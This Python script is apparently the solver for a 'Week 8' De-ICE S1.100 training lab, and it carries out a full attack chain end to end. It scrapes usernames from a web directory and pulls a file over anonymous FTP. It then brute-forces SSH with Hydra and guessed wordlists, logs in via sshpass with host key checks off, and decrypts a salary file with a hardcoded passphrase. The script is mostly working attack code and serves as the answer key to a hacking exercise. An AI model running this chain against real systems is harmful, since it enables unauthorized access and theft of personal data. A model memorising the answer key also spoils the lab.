#!/usr/bin/env python3
"""Week 8 solver — De-ICE S1.100 recon, FTP, SSH brute force, decryption."""
import json
import os
import re
import socket
import subprocess
import time


def run(cmd, timeout=180):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, p.stdout, p.stderr


def wait_tcp(host, port, timeout=180):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def main():
    wait_tcp("web", 80)
    wait_tcp("ftp", 21)
    wait_tcp("ssh-target", 22)
    wait_tcp("mail", 110)
    out = {}

    _, page, _ = run(["curl", "-sS", "http://web"])
    rows = re.findall(r"<tr>(.*?)</tr>", page, re.S)
    directory = []
    for row in rows:
        cells = [re.sub(r"<[^>]+>", "", c).strip() for c in re.findall(r"<td>(.*?)</td>", row, re.S)]
        if len(cells) >= 4 and "@" in cells[2]:
            directory.append(
                {"name": cells[0], "department": cells[1], "email": cells[2], "ext": cells[3]}
            )
    out["employee_directory"] = directory
    out["usernames"] = sorted({r["email"].split("@")[0] for r in directory})

    # Anonymous FTP download (curl avoids needing an ftp client)
    run(["curl", "-s", "--fail", "ftp://anonymous:anonymous@ftp/incoming/salary_dec2003.csv.enc",
         "-o", "/tmp/w8_salary.enc"])
    out["ftp_file_downloaded"] = os.path.exists("/tmp/w8_salary.enc") and os.path.getsize("/tmp/w8_salary.enc") > 0
    out["ftp_file_size"] = os.path.getsize("/tmp/w8_salary.enc") if os.path.exists("/tmp/w8_salary.enc") else 0

    # Mail banners (POP3 / IMAP)
    _, pop3, _ = run(["bash", "-lc", "timeout 4 bash -c 'exec 3<>/dev/tcp/mail/110; head -1 <&3'"])
    _, imap, _ = run(["bash", "-lc", "timeout 4 bash -c 'exec 3<>/dev/tcp/mail/143; head -1 <&3'"])
    out["pop3_banner"] = pop3.strip()
    out["imap_banner"] = imap.strip()

    # Generate wordlists and run Hydra
    users = ["aadams", "bbanter", "ccoffee", "ddeeds", "eeikman", "root", "admin"]
    passwords = [
        "password", "password123", "123456", "admin", "root", "aadams", "bbanter",
        "ccoffee", "ddeeds", "eeikman", "smadaa", "retnabtb", "eeffocc", "sdeedd",
        "namkie", "company", "deice", "2003", "2004", "security", "welcome", "letmein",
    ]
    with open("/tmp/w8_users.txt", "w") as f:
        f.write("\n".join(users) + "\n")
    with open("/tmp/w8_pw.txt", "w") as f:
        f.write("\n".join(passwords) + "\n")
    rc, hydra_out, hydra_err = run(
        ["hydra", "-L", "/tmp/w8_users.txt", "-P", "/tmp/w8_pw.txt", "ssh://ssh-target", "-t", "1", "-f", "-I"],
        timeout=180,
    )
    m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", hydra_out)
    user = m.group(1) if m else ""
    pw = m.group(2) if m else ""
    out["ssh_credentials"] = {"username": user, "password": pw}
    if user:
        _, who, _ = run(
            ["sshpass", "-p", pw, "ssh", "-o", "StrictHostKeyChecking=no",
             "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=5",
             f"{user}@ssh-target", "id; hostname"],
            timeout=30,
        )
        out["ssh_id_output"] = who.strip()

    # Decrypt salary file
    if out["ftp_file_downloaded"]:
        run(["openssl", "enc", "-aes-256-cbc", "-d", "-salt", "-in", "/tmp/w8_salary.enc",
             "-out", "/tmp/w8_salary.csv", "-k", "HeadOfSecurity"], timeout=30)
        if os.path.exists("/tmp/w8_salary.csv"):
            with open("/tmp/w8_salary.csv") as f:
                lines = [x.strip() for x in f.read().splitlines() if x.strip()]
            out["decryption_password"] = "HeadOfSecurity"
            out["salary_csv_header"] = lines[0] if lines else ""
            out["salary_rows"] = lines[1:] if lines else []
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
